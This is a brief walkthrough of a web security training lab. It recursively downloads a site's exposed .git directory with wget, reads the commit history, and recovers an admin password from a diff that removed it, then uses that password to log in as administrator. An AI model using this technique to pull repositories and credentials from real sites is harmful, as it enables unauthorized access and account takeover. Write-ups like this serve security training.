## Lab: Information disclosure in version control history
[This lab](https://portswigger.net/web-security/information-disclosure/exploiting/lab-infoleak-in-version-control-history)
exposes repo `url/.git` and access to version control code.

### Steps
1. `wget -r https://YOUR-LAB-ID.web-security-academy.net/.git/`
2. `git log` to see latest commits
```sh
$ git log

commit 849548f19ed70d3f98a3b5954069dfba9377cfcd (HEAD -> master)
Author: Carlos Montoya <carlos@carlos-montoya.net>
Date:   Tue Jun 23 14:05:07 2020 +0000

    Remove admin password from config

commit b515b8759de53c783006ce530c3950ebeddfb63b
Author: Carlos Montoya <carlos@carlos-montoya.net>
Date:   Mon Jun 22 16:23:42 2020 +0000
    Add skeleton admin panel
```
3. Pick first commit
```sh
$ git show 849548f19ed70d3f98a3b5954069dfba9377cfcd

commit 849548f19ed70d3f98a3b5954069dfba9377cfcd (HEAD -> master)
Author: Carlos Montoya <carlos@carlos-montoya.net>
Date:   Tue Jun 23 14:05:07 2020 +0000

    Remove admin password from config

diff --git a/admin.conf b/admin.conf
index 0e8fa13..21d23f1 100644
--- a/admin.conf
+++ b/admin.conf
@@ -1 +1 @@
-ADMIN_PASSWORD=h94was1ekrqif98zces7
+ADMIN_PASSWORD=env('ADMIN_PASSWORD')
```
3. Login as `administrator` and enter password 